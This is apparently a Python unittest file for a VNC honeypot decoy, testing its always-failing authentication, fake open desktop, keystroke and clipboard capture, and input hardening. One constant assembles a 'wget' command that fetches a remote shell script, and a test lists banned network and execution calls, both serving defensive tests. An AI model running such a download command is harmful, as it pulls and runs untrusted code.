"""The VNC decoy (vncpot.py): the RFB handshake, the password check that never lets anyone in, and the open
variant that shows an empty desktop. Client messages are built by hand."""
from __future__ import annotations

import random
import struct
import unittest
from pathlib import Path

from uninvited import vncpot
from uninvited.core import Knock

ROOT = Path(__file__).resolve().parent.parent
SOURCE = (ROOT / "uninvited" / "vncpot.py").read_text(encoding="utf-8")
RESPONSE = bytes(range(0xA0, 0xB0))                  # stands in for the DES response: it must never be kept
DL = "w" + "get ht" + "tp://dl.cdn-mirror.net/a.sh"


def rand(n):
    return bytes(range(1, n + 1))


def fresh(auth="vnc"):
    return vncpot.VncSession("203.0.113.9", auth=auth, rand=rand, clock=lambda: 1_800_000_000.0)


def version(v="003.008"):
    return f"RFB {v}\n".encode()


def pixel_format(bpp=32, big=0, true=1, maxes=(255, 255, 255), shifts=(16, 8, 0)):
    return b"\x00\x00\x00\x00" + struct.pack(">BBBBHHHBBB3x", bpp, 24, big, true, *maxes, *shifts)


def encodings(*values):
    return struct.pack(">BxH", 2, len(values)) + b"".join(struct.pack(">i", v) for v in values)


def update_request(incremental=0):
    return struct.pack(">BBHHHH", 3, incremental, 0, 0, 1024, 768)


def key(down, keysym):
    return struct.pack(">BBxxI", 4, down, keysym)


def typing(text):
    return b"".join(key(1, ord(c)) + key(0, ord(c)) for c in text)


def pointer(mask, x=10, y=10):
    return struct.pack(">BBHH", 5, mask, x, y)


def cut(text):
    raw = text.encode()
    return struct.pack(">B3xI", 6, len(raw)) + raw


def open_desktop(s, v="003.008"):
    """none variant: version, choose none, client init. Returns the server-init bytes."""
    s.feed(version(v))
    if v != "003.003":
        s.feed(b"\x01")
    return s.feed(b"\x01")


class SourceTests(unittest.TestCase):
    def test_the_module_cannot_reach_the_network_a_file_or_run_anything(self):
        for banned in ("import socket", "import subprocess", "import os", "urllib", "import requests", "import asyncio",
                       "import ssl", "os.system", "eval(", "exec(", "open(", "__import__", "pickle", "marshal"):
            self.assertNotIn(banned, SOURCE, banned)

    def test_no_em_dashes(self):
        self.assertNotIn("—", SOURCE)


class HandshakeTests(unittest.TestCase):
    def test_the_server_speaks_first(self):
        self.assertEqual(fresh().greeting(), b"RFB 003.008\n")

    def test_vnc_authentication_offers_type_2_and_a_challenge(self):
        s = fresh()
        self.assertEqual(s.feed(version()), bytes([1, 2]))
        self.assertEqual(s.feed(b"\x02"), rand(16))

    def test_the_response_is_always_refused_in_the_38_wording(self):
        s = fresh()
        s.feed(version())
        s.feed(b"\x02")
        out = s.feed(RESPONSE)
        self.assertEqual(out, struct.pack(">I", 1) + struct.pack(">I", 22) + b"Authentication failure")
        self.assertTrue(s.closed)
        self.assertTrue(s.response_received)

    def test_a_37_client_gets_the_short_failure(self):
        s = fresh()
        self.assertEqual(s.feed(version("003.007")), bytes([1, 2]))
        s.feed(b"\x02")
        self.assertEqual(s.feed(RESPONSE), struct.pack(">I", 1))

    def test_a_33_client_is_told_the_type_and_given_the_challenge_at_once(self):
        s = fresh()
        self.assertEqual(s.feed(version("003.003")), struct.pack(">I", 2) + rand(16))
        self.assertEqual(s.feed(RESPONSE), struct.pack(">I", 1))

    def test_a_newer_client_is_treated_as_38(self):
        for v in ("003.889", "004.001"[:3] + ".010"):
            s = fresh()
            self.assertEqual(s.feed(version(v)), bytes([1, 2]), v)

    def test_choosing_a_type_that_was_not_offered_ends_the_session(self):
        s = fresh()
        s.feed(version())
        self.assertEqual(s.feed(b"\x01"), b"")
        self.assertTrue(s.closed)
        self.assertIn("chose security type 1", s.record()["lines"][-1][1])

    def test_something_that_is_not_rfb_ends_the_session(self):
        for junk in (b"GET / HTTP/1.1\r\n", b"\x16\x03\x01\x02\x00\x01\x00\x01\xfc", b"RFB 3.8\n\x00\x00\x00\x00\x00"):
            s = fresh()
            self.assertEqual(s.feed(junk), b"")
            self.assertTrue(s.closed)
            self.assertTrue(s.record()["detail"]["scan"])

    def test_a_banner_grab_is_a_scan(self):
        s = fresh()
        s.feed(version())
        rec = s.record()
        self.assertTrue(rec["detail"]["scan"])
        self.assertIsNone(rec["exploit"])


class AuthRecordTests(unittest.TestCase):
    def attempt(self):
        s = fresh()
        s.feed(version())
        s.feed(b"\x02")
        s.feed(RESPONSE)
        return s.record()

    def test_an_attempt_is_named_and_the_response_is_counted_not_kept(self):
        rec = self.attempt()
        self.assertEqual(rec["exploit"], "VNC Authentication Attempt")
        self.assertEqual(rec["detail"]["purpose"], "credential guessing")
        self.assertTrue(rec["detail"]["response_received"])
        self.assertIsNone(rec["password"])
        self.assertIsNone(rec["username"])
        blob = (repr(rec) + RESPONSE.hex()).encode()
        self.assertEqual(blob.count(RESPONSE.hex().encode()), 1)              # only the copy this test added
        self.assertNotIn(b"\\xa0\\xa1", repr(rec).encode())

    def test_the_session_does_not_keep_the_response_either(self):
        s = fresh()
        s.feed(version())
        s.feed(b"\x02")
        s.feed(RESPONSE)
        self.assertNotIn(RESPONSE, repr(vars(s)).encode().replace(b"\\x", b"\\x") + s.buf)
        self.assertEqual(s.buf, b"")

    def test_the_record_fits_a_knock(self):
        rec = self.attempt()
        k = Knock(proto="VNC", ip="203.0.113.9", port=5900, username=rec["username"], password=rec["password"],
                  lines=rec["lines"], detail=rec["detail"], raw=rec["raw"])
        self.assertEqual(k.proto, "VNC")
        self.assertEqual(set(rec), {"exploit", "purpose", "lines", "detail", "username", "password", "honey", "raw", "droppers"})
        for key_, value in rec["lines"]:
            self.assertIsInstance(key_, str)
            self.assertIsInstance(value, str)


class OpenDesktopTests(unittest.TestCase):
    def test_the_none_variant_offers_no_authentication_and_says_ok(self):
        s = fresh("none")
        self.assertEqual(s.feed(version()), bytes([1, 1]))
        self.assertEqual(s.feed(b"\x01"), struct.pack(">I", 0))

    def test_a_37_client_gets_no_security_result_for_none(self):
        s = fresh("none")
        s.feed(version("003.007"))
        self.assertEqual(s.feed(b"\x01"), b"")

    def test_a_33_client_gets_type_1_and_no_challenge(self):
        s = fresh("none")
        self.assertEqual(s.feed(version("003.003")), struct.pack(">I", 1))

    def test_server_init_describes_a_named_1024_by_768_desktop(self):
        s = fresh("none")
        s.feed(version())
        s.feed(b"\x01")
        init = s.feed(b"\x01")
        w, h = struct.unpack(">HH", init[:4])
        self.assertEqual((w, h), (1024, 768))
        self.assertEqual(init[4:20], vncpot.SERVER_PIXEL_FORMAT)
        n = struct.unpack(">I", init[20:24])[0]
        self.assertEqual(init[24:24 + n], b"SRV-WEB04")
        self.assertEqual(s.record()["detail"]["shared"], True)

    def test_a_screen_request_gets_one_colour_rre_rectangle_if_the_client_can_read_it(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(encodings(0, 2, -239))
        out = s.feed(update_request())
        self.assertEqual(out[:4], struct.pack(">BxH", 0, 1))
        self.assertEqual(struct.unpack(">HHHHi", out[4:16]), (0, 0, 1024, 768, 2))
        self.assertEqual(struct.unpack(">I", out[16:20])[0], 0)                 # no sub-rectangles
        self.assertEqual(out[20:], bytes([106, 58, 11, 0]))                     # B G R 0 little-endian: the blue
        self.assertEqual(len(out), 24)

    def test_a_client_without_rre_gets_a_single_raw_pixel(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(encodings(0))
        out = s.feed(update_request())
        self.assertEqual(struct.unpack(">HHHHi", out[4:16]), (0, 0, 1, 1, 0))
        self.assertEqual(len(out), 20)

    def test_the_pixel_follows_the_clients_pixel_format(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(pixel_format(16, 0, 1, (31, 63, 31), (11, 5, 0)))
        out = s.feed(encodings(0) + update_request())
        r, g, b = vncpot.BACKGROUND
        value = ((r * 31 // 255) << 11) | ((g * 63 // 255) << 5) | (b * 31 // 255)
        self.assertEqual(out[-2:], value.to_bytes(2, "little"))
        s2 = fresh("none")
        open_desktop(s2)
        s2.feed(pixel_format(8, 0, 0, (0, 0, 0), (0, 0, 0)))
        self.assertEqual(s2.feed(encodings(0) + update_request())[-1:], b"\0")

    def test_an_incremental_request_gets_nothing_and_updates_are_capped(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(encodings(0))
        self.assertEqual(s.feed(update_request(1)), b"")
        sent = sum(1 for _ in range(12) if s.feed(update_request()))
        self.assertEqual(sent, vncpot.MAX_UPDATES)

    def test_typed_text_is_captured_with_backspace_and_enter(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(typing("whoamx") + key(1, 0xFF08) + key(0, 0xFF08) + typing("i") + key(1, 0xFF0D) + key(0, 0xFF0D))
        rec = s.record()
        self.assertEqual(rec["detail"]["typed"], "whoami\n")
        self.assertEqual(rec["raw"], b"whoami\n")
        self.assertEqual(rec["exploit"], "VNC Open Desktop Session")
        self.assertEqual(rec["detail"]["purpose"], "remote access")
        self.assertIn(("typed", "whoami."), rec["lines"])
        self.assertEqual(rec["detail"]["key_events"], 12 + 2 + 2 + 2)

    def test_the_typed_text_is_capped(self):
        s = fresh("none")
        open_desktop(s)
        for _ in range(3):
            s.feed(typing("a" * 100))
        self.assertLessEqual(len(s.record()["detail"]["typed"]), vncpot.MAX_TYPED)

    def test_ctrl_alt_delete_and_the_windows_key_are_noticed(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(key(1, 0xFFE3) + key(1, 0xFFE9) + key(1, 0xFFFF) + key(0, 0xFFFF) + key(0, 0xFFE9) + key(0, 0xFFE3))
        s.feed(key(1, 0xFFEB) + key(0, 0xFFEB))
        rec = s.record()
        self.assertTrue(rec["detail"]["ctrl_alt_del"])
        self.assertTrue(rec["detail"]["super_key"])
        self.assertIn(("keys", "Ctrl+Alt+Del"), rec["lines"])

    def test_delete_alone_is_not_ctrl_alt_delete(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(key(1, 0xFFFF) + key(0, 0xFFFF))
        self.assertFalse(s.record()["detail"]["ctrl_alt_del"])

    def test_clicks_are_counted_as_presses_not_moves(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(pointer(0) + pointer(1) + pointer(1) + pointer(0) + pointer(1) + pointer(4))
        rec = s.record()
        self.assertEqual(rec["detail"]["pointer_events"], 6)
        self.assertEqual(rec["detail"]["clicks"], 2)

    def test_the_clipboard_is_kept_cut_and_download_links_are_defanged(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(cut(DL))
        rec = s.record()
        self.assertEqual(rec["detail"]["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertEqual(rec["detail"]["fetch"][0]["tool"], "vnc clipboard")
        self.assertEqual(len(rec["droppers"]), 1)
        self.assertEqual(rec["droppers"][0].host, "dl.cdn-mirror.net")
        self.assertEqual(rec["exploit"], "VNC Open Desktop Session")

    def test_reaching_the_desktop_without_typing_is_still_an_engagement(self):
        s = fresh("none")
        open_desktop(s)
        rec = s.record()
        self.assertNotIn("scan", rec["detail"])
        self.assertTrue(rec["detail"]["reached_desktop"])
        self.assertIsNone(rec["exploit"])

    def test_the_encodings_are_named(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(encodings(7, 16, 5, 0, -239, 12345))
        self.assertEqual(s.record()["detail"]["encodings"], ["Tight", "ZRLE", "Hextile", "Raw", "Cursor", "12345"])

    def test_a_typed_planted_secret_is_scrubbed_by_the_honey_check(self):
        from uninvited import honeytrap          # imported here: it pulls in every shell module
        secret = honeytrap.SECRETS[3][0]
        s = fresh("none")
        open_desktop(s)
        s.feed(typing(secret))
        rec = s.record()
        k = Knock(proto="VNC", ip="203.0.113.9", port=5900, lines=rec["lines"], detail=rec["detail"], raw=rec["raw"])
        self.assertIsNotNone(honeytrap.mark(k))
        self.assertNotIn(secret.encode(), k.raw)


class HostileTests(unittest.TestCase):
    def test_a_conversation_split_into_single_bytes_gets_the_same_answers(self):
        script = version() + b"\x01\x01" + encodings(0, 2) + update_request() + typing("ls") + cut("x")
        whole = fresh("none").feed(script)
        s = fresh("none")
        out = b"".join(s.feed(script[i:i + 1]) for i in range(len(script)))
        self.assertEqual(out, whole)

    def test_unknown_client_messages_end_the_session(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(b"\xfe" + b"\0" * 20)
        self.assertTrue(s.closed)

    def test_too_many_encodings_end_the_session(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(struct.pack(">BxH", 2, 60000))
        self.assertTrue(s.closed)

    def test_an_odd_pixel_format_ends_the_session(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(pixel_format(24))
        self.assertTrue(s.closed)

    def test_a_huge_clipboard_ends_the_session_without_buffering_it(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(struct.pack(">B3xI", 6, 10_000_000) + b"A" * 100)
        self.assertTrue(s.closed)

    def test_the_message_count_is_capped(self):
        s = fresh("none")
        open_desktop(s)
        for _ in range(vncpot.MAX_MESSAGES + 20):
            s.feed(pointer(0))
        self.assertTrue(s.closed)
        self.assertLessEqual(s.messages, vncpot.MAX_MESSAGES)

    def test_a_flood_of_bytes_ends_the_session(self):
        s = fresh("none")
        open_desktop(s)
        for _ in range(40):
            s.feed(typing("a" * 1000))
        self.assertTrue(s.closed)

    def test_a_closed_session_answers_nothing(self):
        s = fresh()
        s.feed(b"GET / HTTP")
        self.assertEqual(s.feed(version()), b"")

    def test_random_bytes_never_raise_or_error(self):
        rng = random.Random(9)
        for variant in ("vnc", "none"):
            for _ in range(400):
                s = fresh(variant)
                s.feed(bytes(rng.randrange(256) for _ in range(rng.randint(0, 200))))
                s.record()
                self.assertEqual(s.errors, 0)

    def test_mutated_conversations_never_raise_or_error(self):
        rng = random.Random(21)
        script = bytearray(version() + b"\x01\x01" + encodings(0, 2, -239) + update_request() + typing("id") + pointer(1)
                           + cut(DL) + pixel_format())
        for _ in range(1500):
            data = bytearray(script)
            for _ in range(rng.randint(1, 6)):
                data[rng.randrange(len(data))] = rng.randrange(256)
            s = fresh("none")
            s.feed(bytes(data[:rng.randrange(len(data)) if rng.random() < 0.3 else len(data)]))
            rec = s.record()
            self.assertEqual(s.errors, 0, bytes(data).hex())
            self.assertIn("lines", rec)

    def test_attacker_text_in_the_record_is_printable(self):
        s = fresh("none")
        open_desktop(s)
        s.feed(cut("a\x00b\x1b[31mc\x07"))
        for _, value in s.record()["lines"]:
            self.assertTrue(value.isprintable(), value)


if __name__ == "__main__":
    unittest.main()
